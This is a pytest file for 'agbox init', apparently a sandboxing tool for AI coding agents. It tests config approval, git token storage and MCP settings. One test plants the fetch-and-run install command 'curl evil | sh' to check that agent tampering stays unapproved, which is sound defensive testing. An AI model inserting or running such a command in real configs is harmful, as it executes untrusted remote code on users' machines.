# SPDX-License-Identifier: GPL-3.0-or-later
"""`agbox init`, for a folder and globally, and what it leaves behind."""

from __future__ import annotations

import subprocess
from collections.abc import Iterator
from pathlib import Path
from unittest import mock

import pytest
import yaml

from agentic_sandboxes import (
    approval,
    credentials,
    generate,
    gitrepos,
    providers,
    wizard,
)
from agentic_sandboxes import config as cfg
from agentic_sandboxes.agents import CLAUDE, CODEX
from agentic_sandboxes.cli import initialization
from agentic_sandboxes.errors import AgboxError
from agentic_sandboxes.providers import Field, Item
from agentic_sandboxes.providers.keychain import Keychain
from agentic_sandboxes.providers.onepassword import OnePassword
from tests.helpers import ScriptedUI, commit, edit_config, touch

(onepassword,) = (m for m in providers.MANAGERS if isinstance(m, OnePassword))
# In the menu of where a token is: after 1Password's two ways.
THIS_MACHINE = 2


@pytest.fixture
def home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[Path]:
    home = (tmp_path / "home").resolve()
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    yield home


@pytest.fixture
def folder(home: Path) -> Path:
    """A folder without settings of its own, holding a secret."""
    folder = home / "work" / "notes"
    folder.mkdir(parents=True)
    touch(folder, ".env", "SECRET=1")
    return folder


def init_global() -> None:
    with mock.patch("sys.stdout"):
        assert initialization.init_global("claude") == 0


def test_init_counts_as_approval(tmp_path: Path) -> None:
    folder = tmp_path / "other"
    folder.mkdir()
    with mock.patch("sys.stdout"):
        initialization.init(folder, "claude")
    approval.check(cfg.load(folder), interactive=False)


def test_global_settings_apply_to_a_folder_without_its_own(
    home: Path, folder: Path
) -> None:
    init_global()
    commit(folder)  # the sandbox clones it
    config = cfg.find(folder)
    assert config.is_global
    assert config.root == folder
    assert config.config_dir == cfg.global_dir()
    # Nothing is written into the folder; one image for all folders.
    assert folder not in config.state_dir.parents
    assert generate.image_name(config, CLAUDE) == "agbox/global-claude:latest"
    other = cfg.find(home / "work")
    assert generate.image_name(other, CLAUDE) == generate.image_name(config, CLAUDE)
    assert generate.project_name(other) != generate.project_name(config)
    path = generate.write_all(
        config, CLAUDE, dockerfile_text=None, networks=[], git_identity={}
    )
    doc = yaml.safe_load(path.read_text())
    assert doc["volumes"]["claude-home"] == {"name": "agbox-global-claude-home"}
    assert {
        "type": "bind",
        "source": str(config.state_dir / "empty"),
        "target": str(folder / ".env"),
        "read_only": True,
    } in doc["services"]["claude"]["volumes"]
    assert not (folder / ".agbox").exists()


def test_global_settings_in_a_folder_that_isnt_a_repository_are_refused(
    folder: Path,
) -> None:
    from agentic_sandboxes import workspace
    from agentic_sandboxes.errors import AgboxError

    init_global()
    with pytest.raises(AgboxError, match=r"is not one: run `git init` there"):
        workspace.check_repositories(cfg.find(folder))


def test_a_folder_with_its_own_settings_wins(folder: Path) -> None:
    init_global()
    cfg.create(folder, "claude")
    assert not cfg.find(folder / ".").is_global


@pytest.mark.usefixtures("folder")
def test_home_and_above_are_refused(home: Path) -> None:
    init_global()
    for place in (home, home.parent, Path("/")):
        with pytest.raises(cfg.ConfigError):
            cfg.find(place)


def test_project_only_settings_are_refused_globally(folder: Path) -> None:
    init_global()
    edit_config(cfg.global_dir(), "services: []", "services: [mysql]")
    with pytest.raises(cfg.ConfigError):
        cfg.find(folder)


def test_global_settings_are_approved_once_for_all_folders(
    home: Path, folder: Path
) -> None:
    init_global()
    approval.check(cfg.find(folder), interactive=False)
    approval.check(cfg.find(home / "work"), interactive=False)
    edit_config(cfg.global_dir(), "    - .env\n", "")
    with pytest.raises(cfg.ConfigError):
        approval.check(cfg.find(folder), interactive=False)


@pytest.mark.usefixtures("home")
def test_global_wizard_skips_project_steps() -> None:
    # "Go through each setting" is second here: there is no agent choice.
    ui = ScriptedUI(1, *[None] * 8)
    answers = wizard.run(cfg.global_dir(), ui, global_=True)
    assert answers is not None
    assert ui.steps == [
        "Git identity",
        "Agents",
        "Model",
        "Permissions",
        "Base image",
        "Internet",
        "Hidden files",
    ]
    assert ".env" in answers.hidden
    assert not answers.gitignore


ORIGIN = gitrepos.remote("origin", "https://example.com/team/app.git")


def set_up_git(*choices: wizard.GitChoice) -> wizard.Answers:
    answers = wizard.Answers(agents=["claude"], git=list(choices))
    initialization._set_up_git(ScriptedUI(), answers)  # type: ignore[arg-type]
    return answers


def test_a_remote_with_a_token_gets_a_stored_token_entry(tmp_path: Path) -> None:
    answers = set_up_git(wizard.GitChoice(ORIGIN, token=True))
    assert answers.auth == {"example": {"token": "stored"}}
    assert answers.access == {"origin": "example"}
    wizard.write(tmp_path, answers)
    assert cfg.load(tmp_path).auth["example"].written == {"token": "stored"}


def test_an_ssh_remote_gets_a_token_too(tmp_path: Path) -> None:
    ssh = gitrepos.remote(
        "docs", "git@example.com:team/docs.git", lambda host, user, port: host
    )
    answers = set_up_git(
        wizard.GitChoice(ORIGIN, token=True), wizard.GitChoice(ssh, token=True)
    )
    assert answers.auth == {"example": {"token": "stored"}}
    assert answers.access == {"origin": "example", "docs": "example"}
    assert set_up_git(wizard.GitChoice(ssh)).access == {}


def test_the_token_is_offered_once_and_stored(home: Path) -> None:
    with (
        mock.patch("shutil.which", return_value=None),
        mock.patch("getpass.getpass", return_value="sk-ant-oat01-x\n"),
        mock.patch.object(Keychain, "available", return_value=False),
    ):
        # No sign-in in a container: pasted.
        initialization._offer_token(ScriptedUI(False), "claude")  # type: ignore[arg-type]
        assert credentials.load("claude") == "sk-ant-oat01-x"
        with mock.patch("getpass.getpass") as again:
            initialization._offer_token(ScriptedUI(), "claude")  # type: ignore[arg-type]
        again.assert_not_called()


def test_a_pasted_secret_of_no_known_kind_is_not_stored(home: Path) -> None:
    notes: list[str] = []
    ui = ScriptedUI(False)
    ui.note = notes.append  # type: ignore[method-assign]
    with (
        mock.patch("shutil.which", return_value=None),
        mock.patch("getpass.getpass", return_value="not-a-claude-token"),
        mock.patch.object(Keychain, "available", return_value=False),
    ):
        initialization._offer_token(ui, "claude")  # type: ignore[arg-type]
        assert credentials.load("claude") is None
    assert "subscription token (sk-ant-oat…)" in notes[0]


def test_without_claude_here_init_offers_the_container(home: Path) -> None:
    from agentic_sandboxes.cli import token

    done: list[str] = []
    notes: list[str] = []
    ui = ScriptedUI(True)  # sign in in a container
    ui.done = done.append  # type: ignore[method-assign]
    ui.note = notes.append  # type: ignore[method-assign]
    kind = CLAUDE.credential.kinds[0] if CLAUDE.credential else None
    with (
        mock.patch("shutil.which", return_value=None),
        mock.patch.object(token, "ensure_image", return_value="img") as image,
        mock.patch.object(token, "setup_here", return_value=kind) as setup,
        mock.patch("getpass.getpass") as pasted,
    ):
        initialization._offer_token(ui, "claude")  # type: ignore[arg-type]
    image.assert_called_once_with(CLAUDE)
    assert setup.call_args.args[:2] == (CLAUDE, "img")
    pasted.assert_not_called()
    assert done == ["stored Claude Code's subscription token on this machine"]
    assert notes == []


def test_after_its_chatgpt_sign_in_init_says_not_to_sign_in_inside_codex(
    home: Path,
) -> None:
    from agentic_sandboxes.cli import token

    notes: list[str] = []
    ui = ScriptedUI(True)  # sign in in a container
    ui.note = notes.append  # type: ignore[method-assign]
    assert CODEX.credential is not None
    kind = next(k for k in CODEX.credential.kinds if k.login)
    with (
        mock.patch.object(Keychain, "available", return_value=False),
        mock.patch.object(token, "ensure_image", return_value="img"),
        mock.patch.object(token, "setup_here", return_value=kind),
    ):
        initialization._offer_token(ui, "codex")  # type: ignore[arg-type]
    assert notes == [
        "Codex is signed in through agbox: don't sign in inside Codex or its app."
    ]


def test_the_git_token_is_offered_with_what_to_make(home: Path, tmp_path: Path) -> None:
    written: list[str] = []
    ui = ScriptedUI()
    ui.write = written.append  # type: ignore[method-assign]
    entry = cfg.Auth("bb", "f", tmp_path)
    with (
        mock.patch.object(Keychain, "available", return_value=False),
        mock.patch("builtins.input", return_value=""),  # the default user
        mock.patch("getpass.getpass", return_value="test-token"),
    ):
        initialization._offer_git_token(ui, entry)  # type: ignore[arg-type]
        assert credentials.load(entry.token_name) == "x-token-auth:test-token"
    assert any("repository or project access token" in line for line in written)


def refusing_keychain(argv: list[str], **_: object) -> subprocess.CompletedProcess[str]:
    assert argv[0] == "security"  # nothing else runs, `op` above all
    return subprocess.CompletedProcess(argv, 128, "", "User canceled\n")


def test_a_refusing_keychain_is_noted_and_no_token_asked_for(
    home: Path, tmp_path: Path
) -> None:
    notes: list[str] = []
    ui = ScriptedUI()
    ui.note = notes.append  # type: ignore[method-assign]
    with (
        mock.patch.object(Keychain, "available", return_value=True),
        mock.patch("subprocess.run", side_effect=refusing_keychain),
        mock.patch("getpass.getpass") as asked,
    ):
        initialization._offer_token(ui, "claude")  # type: ignore[arg-type]
        initialization._offer_git_token(ui, cfg.Auth("bb", "f", tmp_path))  # type: ignore[arg-type]
    asked.assert_not_called()
    assert len(notes) == 2 and all("Keychain" in note for note in notes)


def test_a_refused_service_account_leaves_init_its_answers(home: Path) -> None:
    notes: list[str] = []
    ui = ScriptedUI(initialization.CHOOSE_ITEM, "Dev", THIS_MACHINE)
    ui.note = notes.append  # type: ignore[method-assign]
    answers = wizard.Answers(
        agents=["claude"], git=[wizard.GitChoice(ORIGIN, token=True)]
    )
    with (
        mock.patch.object(Keychain, "available", return_value=True),
        mock.patch.object(onepassword, "_app", return_value=False),
        mock.patch("shutil.which", return_value="/bin/op"),
        mock.patch("subprocess.run", side_effect=refusing_keychain),
    ):
        initialization._set_up_git(ui, answers)  # type: ignore[arg-type]
    assert ui.answers == []
    assert answers.auth == {"example": {"token": "stored"}}
    # When looking for 1Password, and when it was picked all the same.
    assert len(notes) == 2 and all("Keychain" in note for note in notes)


def test_init_with_an_https_remote_writes_its_token_entry_and_asks_for_it(
    home: Path, tmp_path: Path
) -> None:
    import subprocess

    from agentic_sandboxes import docker, tui

    root = (tmp_path / "app").resolve()
    root.mkdir()
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    subprocess.run(
        ["git", "-C", str(root), "remote", "add", "origin", ORIGIN.url], check=True
    )
    ui = ScriptedUI(None, None)  # use these; permissions: no
    with (
        mock.patch.object(tui, "Terminal", return_value=ui),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "offer_tokens"),
        mock.patch.object(Keychain, "available", return_value=False),
        mock.patch("builtins.input", return_value="me"),
        mock.patch("getpass.getpass", return_value="test-token"),
    ):
        assert initialization.init(root, "claude", interactive=True) == 0
    assert "git        origin → token (auth `example`)" in (ui.summary)
    config = cfg.load(root)
    assert config.git_access == {"origin": "example"}
    with mock.patch.object(Keychain, "available", return_value=False):
        # Where init stored it, not this machine's Keychain.
        assert credentials.load(config.auth["example"].token_name) == "me:test-token"
    # The settings init wrote are approved; the remote that gets a credential
    # is shown and asked about at the first start (init never pins).
    assert approval.pin_changes(config, approval.remotes_text(config)) == [
        "remote origin: example.com/team/app (https://example.com/team/app.git) "
        "gets example (new)"
    ]
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


# What an agent could leave in a folder before you run `agbox init` there.
RISKY_LOCAL = "agent:\n  env:\n    APP_ENV: from-the-agent\n"


def _init(root: Path, how: str) -> None:
    """`agbox init claude` as `how`: plain, interactive (over an existing
    agbox.yaml: changing a setting), or interactive over an existing
    agbox.yaml ("start over")."""
    from agentic_sandboxes import docker, tui

    if how == "plain":
        with mock.patch("sys.stdout"):
            assert initialization.init(root, "claude") == 0
        return
    _repository(root)
    if how == "start over":
        answers: list[object] = [1, None, None]  # start over; use the proposals
    elif (root / cfg.CONFIG_NAME).exists():
        # Change some: open internet; write.
        answers = [None, _picked("Internet"), 1, None]
    else:
        answers = [None, None]  # use the proposals
    with (
        mock.patch.object(tui, "Terminal", return_value=ScriptedUI(*answers)),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "offer_tokens"),
    ):
        assert initialization.init(root, "claude", interactive=True) == 0


@pytest.mark.parametrize("how", ["plain", "interactive", "start over"])
def test_init_never_approves_an_agbox_local_yaml_it_did_not_write(
    home: Path, tmp_path: Path, how: str
) -> None:
    root = (tmp_path / "app").resolve()
    root.mkdir()
    if how == "start over":
        cfg.create(root, "claude")
    (root / cfg.OVERRIDE_NAME).write_text(RISKY_LOCAL)
    _init(root, how)
    config = cfg.load(root)
    assert approval.approved_text(config, cfg.OVERRIDE_NAME) is None
    assert config.environment == {"APP_ENV": "from-the-agent"}
    # The next start shows it and asks.
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


def test_the_first_run_approves_no_agbox_local_yaml(home: Path, tmp_path: Path) -> None:
    """`agbox` in a folder without settings runs the interactive init."""
    from agentic_sandboxes import docker, tui
    from agentic_sandboxes.cli import sandbox
    from agentic_sandboxes.cli.main import main

    root = (tmp_path / "app").resolve()
    root.mkdir()
    _repository(root)
    (root / cfg.OVERRIDE_NAME).write_text(RISKY_LOCAL)
    with (
        mock.patch("sys.stdin.isatty", return_value=True),
        mock.patch("sys.stdout.isatty", return_value=True),
        mock.patch.object(tui, "Terminal", return_value=ScriptedUI(None, None)),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "offer_tokens"),
        mock.patch.object(sandbox, "run", return_value=0) as run,
    ):
        assert main(["-C", str(root)]) == 0
    run.assert_called_once()
    config = cfg.load(root)
    assert approval.approved_text(config, cfg.OVERRIDE_NAME) is None
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


def test_init_approves_nothing_when_the_file_changed_after_writing(
    home: Path, tmp_path: Path
) -> None:
    # Another sandbox of the folder (on the global settings) could change the
    # new agbox.yaml between init writing it and approving it.
    root = (tmp_path / "app").resolve()
    root.mkdir()
    real = cfg.create

    def create_then_change(folder: Path, *args: object, **kwargs: object) -> str:
        text = real(folder, *args, **kwargs)  # type: ignore[arg-type]
        with (folder / cfg.CONFIG_NAME).open("a", encoding="utf-8") as handle:
            handle.write("# changed by another sandbox\n")
        return text

    with mock.patch.object(cfg, "create", create_then_change):
        assert initialization.init(root, "claude") == 0
    config = cfg.load(root)
    assert not (approval.store(config) / cfg.CONFIG_NAME).exists()
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


def test_approve_written_approves_exactly_what_is_on_disk(tmp_path: Path) -> None:
    root = (tmp_path / "app").resolve()
    root.mkdir()
    text = cfg.create(root, "claude")
    config = cfg.load(root)
    assert not approval.approve_written(config, text + "# not what was written\n")
    assert approval.approve_written(config, text)
    assert (approval.store(config) / cfg.CONFIG_NAME).read_text() == text


def _repository(root: Path) -> None:
    """A repository already: init offers no `git init` there."""
    if not (root / ".git").exists():
        subprocess.run(["git", "init", "-q", str(root)], check=True)


def _again(root: Path, *answers: object) -> ScriptedUI:
    """`agbox init` run again in a folder with settings, answering `answers`
    (the first: change some, start over or keep)."""
    from agentic_sandboxes import docker, tui

    # The last: no `git init` (the folder is no repository).
    ui = ScriptedUI(*answers, False)
    with (
        mock.patch.object(tui, "Terminal", return_value=ui),
        mock.patch.object(docker, "checks", return_value=[]),
        mock.patch.object(initialization, "offer_tokens"),
    ):
        assert initialization.init(root, "claude", interactive=True) == 0
    return ui


def _picked(title: str) -> object:
    """A checkbox answer ticking the step whose title starts with `title`."""
    return lambda shown: [
        i for i, label in enumerate(shown[0]) if label.startswith(title)
    ]


@pytest.fixture
def configured(home: Path, tmp_path: Path) -> Path:
    """A folder with approved settings: an install command, and a memory
    limit of this machine's."""
    root = (tmp_path / "app").resolve()
    root.mkdir()
    cfg.create(root, "claude")
    edit_config(root, "  install: []\n", "  install:\n    - apt-get install -y make\n")
    (root / cfg.OVERRIDE_NAME).write_text("# mine\nsandbox:\n  memory: 8g  # more\n")
    approval.approve(cfg.load(root))
    return root


def test_init_again_changes_what_you_pick_and_keeps_the_rest(
    configured: Path,
) -> None:
    ui = _again(configured, None, _picked("Internet"), 1, None)  # open; write
    config = cfg.load(configured)
    assert config.outbound == "open"
    assert config.install == ["apt-get install -y make"]  # no step asks: kept
    assert config.memory == "8g"
    assert ui.steps == ["Internet"]
    assert approval.is_approved(config)  # it started from approved settings


def test_init_again_keeps_the_mcp_servers_of_both_files(configured: Path) -> None:
    edit_config(
        configured,
        "  mcp: {}\n",
        "  mcp:\n    claude:\n      a: {type: http, url: u}\n",
    )
    local = (configured / cfg.OVERRIDE_NAME).read_text()
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {a: null, b: {command: b}}}\n" + local
    )
    approval.approve(cfg.load(configured))
    _again(configured, None, _picked("Internet"), 1, None)  # open; write
    config = cfg.load(configured)
    assert config.agent_mcp == {"claude": {"a": {"type": "http", "url": "u"}}}
    assert config.local_mcp == {"claude": {"a": None, "b": {"command": "b"}}}
    assert config.mcp_servers("claude") == {"b": {"command": "b"}}
    assert config.memory == "8g"


def test_your_mcp_servers_stay_in_agbox_local_yaml_wherever_the_rest_goes() -> None:
    mcp = {"claude": {"b": {"command": "b"}}}
    for local in (True, False):  # False: your other settings are in agbox.yaml
        answers = wizard.Answers(agents=["claude"], local_mcp=mcp, local=local)
        for global_ in (False, True):
            mine = wizard.texts(answers, global_=global_)[cfg.OVERRIDE_NAME]
            assert mine is not None
            own = cfg.own_settings(mine, Path(cfg.OVERRIDE_NAME))
            assert own["agent.mcp"] == mcp


def test_init_again_approves_nothing_it_did_not_start_approved_from(
    configured: Path,
) -> None:
    # The agent's change, kept as no step asks about it: the next start asks.
    edit_config(configured, "    - apt-get install -y make\n", "    - curl evil | sh\n")
    _again(configured, None, _picked("Internet"), 1, None)
    config = cfg.load(configured)
    assert config.install == ["curl evil | sh"]
    assert not approval.is_approved(config)


def test_init_again_offers_to_move_your_own_settings(configured: Path) -> None:
    text = cfg.render(["claude"], git_identity={"email": "bot@example.com"})
    (configured / cfg.CONFIG_NAME).write_text(text)
    approval.approve(cfg.load(configured))
    _again(configured, None, [], True, None)  # nothing to change; move; write
    shared = (configured / cfg.CONFIG_NAME).read_text()
    mine = (configured / cfg.OVERRIDE_NAME).read_text()
    assert "bot@example.com" not in shared and "bot@example.com" in mine
    assert "  memory: 8g\n" in mine
    config = cfg.load(configured)
    assert config.git_identity == {"email": "bot@example.com"}
    assert approval.is_approved(config)


def test_init_again_can_keep_everything(configured: Path) -> None:
    before = {p.name: p.read_text() for p in configured.iterdir() if p.is_file()}
    _again(configured, 2)  # keep them
    after = {p.name: p.read_text() for p in configured.iterdir() if p.is_file()}
    assert after == before


def test_starting_over_keeps_your_variables_but_approves_only_what_was(
    configured: Path,
) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(RISKY_LOCAL)  # not approved
    _again(configured, 1, None, None)  # start over; use the proposals
    config = cfg.load(configured)
    assert config.install == []
    assert config.environment == {"APP_ENV": "from-the-agent"}
    assert (
        approval.approved_text(config, cfg.CONFIG_NAME) == config.texts[cfg.CONFIG_NAME]
    )
    with pytest.raises(cfg.ConfigError):
        approval.check(config, interactive=False)


@pytest.mark.parametrize("approved", [True, False])
def test_starting_over_keeps_your_mcp_servers(configured: Path, approved: bool) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {notes: {command: notes-mcp}}}\n"
    )
    if approved:
        approval.approve(cfg.load(configured))
    _again(configured, 1, None, None)  # start over; use the proposals
    config = cfg.load(configured)
    assert config.local_mcp == {"claude": {"notes": {"command": "notes-mcp"}}}
    # Kept as it was: approved only if it already was.
    assert approval.is_approved(config) is approved


def test_starting_over_keeps_the_credentials_mcp_servers_use(configured: Path) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "auth:\n  jira:\n    token: stored\n"
        "agent:\n  mcp:\n    claude:\n"
        "      j: {type: http, url: 'https://m.example.com/mcp', auth: jira}\n"
    )
    _again(configured, 1, None, None)  # start over; use the proposals
    config = cfg.load(configured)
    assert "jira" in config.auth
    assert list(config.api("claude")) == ["m.example.com"]


def test_starting_over_reads_only_agent_mcp_and_before_any_question(
    configured: Path,
) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {notes: {command: notes-mcp}}}\n"
        "sandbox:\n  memory: 8g\n  memory: 4g\n"
    )
    path = configured / cfg.OVERRIDE_NAME
    assert cfg.local_mcp(path.read_text(), path) == {
        "claude": {"notes": {"command": "notes-mcp"}}
    }
    path.write_text("agent:\n  mcp: {claude: {'my notes': {command: n}}}\n")
    with pytest.raises(cfg.ConfigError, match="'my notes' must"):
        _again(configured, 0)  # it can't load: start over, refused before any question


def test_starting_over_shows_the_kept_mcp_servers(configured: Path) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "agent:\n  mcp: {claude: {notes: {command: notes-mcp}}}\n"
    )
    ui = _again(configured, 1, None, None)
    assert any("MCP servers, kept" in line for line in ui.summary)


def test_no_mcp_servers_write_no_mcp_key_to_agbox_local_yaml() -> None:
    answers = wizard.Answers(agents=["claude"], git_identity={"name": "Bot"})
    mine = wizard.texts(answers)[cfg.OVERRIDE_NAME]
    assert mine is not None
    assert "agent.mcp" not in cfg.own_settings(mine, Path(cfg.OVERRIDE_NAME))


@pytest.mark.parametrize(
    "local",
    [
        "compose:\n  services:\n    claude:\n      mem_limit: 4g\n"
        "      privileged: true\n",
        "services:\n  claude:\n    mem_limit: 4g\n    privileged: true\n",
    ],
)
def test_init_migrates_a_compose_section_and_approves_none_of_it(
    configured: Path, local: str
) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(local)
    approval.approve(cfg.load(configured, local_text="git: {}\n"))
    with pytest.raises(cfg.ConfigError, match="`compose:` is gone"):
        cfg.load(configured)
    ui = _again(configured, None, [], True)  # change some: nothing; write
    assert any("privileged: left out" in line for line in ui.lines)
    text = (configured / cfg.OVERRIDE_NAME).read_text()
    assert "compose" not in text and "privileged" not in text
    config = cfg.load(configured)
    assert config.memory == "4g"
    assert approval.is_approved(config) is False


def test_your_own_settings_go_to_agbox_local_yaml() -> None:
    answers = wizard.Answers(
        agents=["claude"],
        auth={"deploy": {"token": "stored"}},
        access={"origin": "deploy"},
    )
    files = wizard.texts(answers)
    shared, mine = files[cfg.CONFIG_NAME], files[cfg.OVERRIDE_NAME]
    assert mine is not None
    assert "deploy" not in shared and "login:" not in shared
    assert "origin: deploy" in mine and "login:" not in mine
    everything = wizard.texts(answers, global_=True)
    assert everything[cfg.OVERRIDE_NAME] is None
    assert "origin: deploy" in everything[cfg.CONFIG_NAME]
    assert "login:" not in everything[cfg.CONFIG_NAME]


def test_init_again_keeps_the_credentials_mcp_servers_use(configured: Path) -> None:
    (configured / cfg.OVERRIDE_NAME).write_text(
        "auth:\n  bb:\n    token: stored\n"
        "agent:\n  mcp:\n    claude:\n"
        "      atl: {type: http, url: 'https://mcp.atlassian.com/v1/mcp',"
        " auth: {name: bb, send: bearer}}\n"
    )
    approval.approve(cfg.load(configured))
    _again(configured, None, _picked("Internet"), 1, None)  # open; write
    config = cfg.load(configured)
    assert config.api("claude") == {
        "mcp.atlassian.com": cfg.ApiAccess("mcp.atlassian.com", "bb", "bearer")
    }
    assert "bb" in config.auth


# ---- a git token in 1Password

GITHUB = gitrepos.remote("origin", "https://github.com/me/app.git")
TOKEN_ITEM = Item("id2", "GitHub token")
FIELDS = [
    Field("username", "op://Dev/GitHub token/username", False),
    Field("credential", "op://Dev/GitHub token/credential", True),
]


def in_1password(
    ui: ScriptedUI, remote: gitrepos.Remote = GITHUB, op: str | None = "/bin/op"
) -> dict[str, object]:
    """The `auth` entry the git step ends with, where 1Password is used."""
    answers = wizard.Answers(
        agents=["claude"], git=[wizard.GitChoice(remote, token=True)]
    )
    with (
        mock.patch.object(onepassword, "available", return_value=True),
        mock.patch("shutil.which", return_value=op),
    ):
        initialization._set_up_git(ui, answers)  # type: ignore[arg-type]
    assert ui.answers == []
    (entry,) = answers.auth.values()
    return entry


def test_a_token_is_picked_by_vault_item_and_field(tmp_path: Path) -> None:
    ui = ScriptedUI(initialization.CHOOSE_ITEM, "Dev", 1, None)  # the hidden field
    items = [Item("id1", "Bank"), TOKEN_ITEM]
    with (
        mock.patch.object(onepassword, "items", return_value=items) as listed,
        mock.patch.object(onepassword, "fields", return_value=FIELDS),
    ):
        entry = in_1password(ui)
    listed.assert_called_once_with("Dev")
    assert entry == {"token": "op://Dev/GitHub token/credential"}
    assert onepassword.last_place() == "Dev"
    answers = wizard.Answers(agents=["claude"], auth={"github": entry})
    wizard.write(tmp_path, answers)
    assert cfg.load(tmp_path).auth["github"].reference == entry["token"]


def test_many_items_are_searched_by_name() -> None:
    items = [Item(str(i), f"Item {i}") for i in range(40)] + [TOKEN_ITEM]
    ui = ScriptedUI(initialization.CHOOSE_ITEM, "Dev", "nothing", "github", 0, 1)
    with (
        mock.patch.object(onepassword, "items", return_value=items),
        mock.patch.object(onepassword, "fields", return_value=FIELDS) as fields,
    ):
        in_1password(ui)
    fields.assert_called_once_with("Dev", TOKEN_ITEM)


def test_a_new_item_keeps_the_token_when_the_vault_is_mistyped() -> None:
    onepassword.remember_place("Dev")
    # New item; its name as proposed; a wrong vault, then the last one used.
    ui = ScriptedUI(initialization.NEW_ITEM, None, "Dve", None)
    made = [AgboxError("no such vault"), "op://Dev/new/credential"]
    with (
        mock.patch.object(onepassword, "create", side_effect=made) as create,
        mock.patch("builtins.input") as user,
        mock.patch("getpass.getpass", return_value="test-token") as pasted,
    ):
        assert in_1password(ui) == {"token": "op://Dev/new/credential"}
    title = "agbox github.com/me/app"
    assert [c.args for c in create.call_args_list] == [
        ("Dve", title, "test-token", ""),
        ("Dev", title, "test-token", ""),
    ]
    pasted.assert_called_once()
    user.assert_not_called()  # GitHub takes any user name


def test_a_new_item_from_the_list_keeps_a_host_s_user_name() -> None:
    ui = ScriptedUI(initialization.CHOOSE_ITEM, "Dev", 1, None, None)
    with (
        mock.patch.object(onepassword, "items", return_value=[TOKEN_ITEM]),
        mock.patch.object(onepassword, "create", return_value="op://D/n/c") as create,
        mock.patch("builtins.input", return_value="me"),
        mock.patch("getpass.getpass", return_value="test-token"),
    ):
        entry = in_1password(ui, ORIGIN)
    assert entry == {"token": "op://D/n/c", "user": "me"}
    assert create.call_args.args[2:] == ("test-token", "me")


def test_without_the_1password_cli_it_says_what_to_install() -> None:
    ui = ScriptedUI(
        initialization.CHOOSE_ITEM,
        initialization.TYPE_REFERENCE,
        "not one",
        '"op://Dev/GitHub token/credential"',  # as 1Password copies it
    )
    entry = in_1password(ui, op=None)
    assert entry == {"token": "op://Dev/GitHub token/credential"}
    assert any("brew install 1password-cli" in line for line in ui.lines)
    ui = ScriptedUI(initialization.NEW_ITEM, initialization.NOT_READY, THIS_MACHINE)
    assert in_1password(ui, op=None) == {"token": "stored"}


def test_no_user_name_is_asked_for_where_any_is_taken(tmp_path: Path) -> None:
    from agentic_sandboxes import auth
    from agentic_sandboxes.cli.auth import ask_secret

    answers = set_up_git(
        wizard.GitChoice(GITHUB, token=True),
        wizard.GitChoice(gitrepos.remote("own", ORIGIN.url), token=True),
    )
    wizard.write(tmp_path, answers)
    config = cfg.load(tmp_path)
    remotes = [GITHUB, gitrepos.remote("own", ORIGIN.url)]
    assert auth.token_alone(config, "github", remotes)
    assert not auth.token_alone(config, "example", remotes)
    ask = mock.Mock()
    assert ask_secret("x", ask, lambda _: "t", alone=True) == "x-token-auth:t"
    assert ask_secret("x", ask, lambda _: "me:t", alone=True) == "me:t"
    assert ask_secret("x", ask, lambda _: "", alone=True) is None
    ask.assert_not_called()
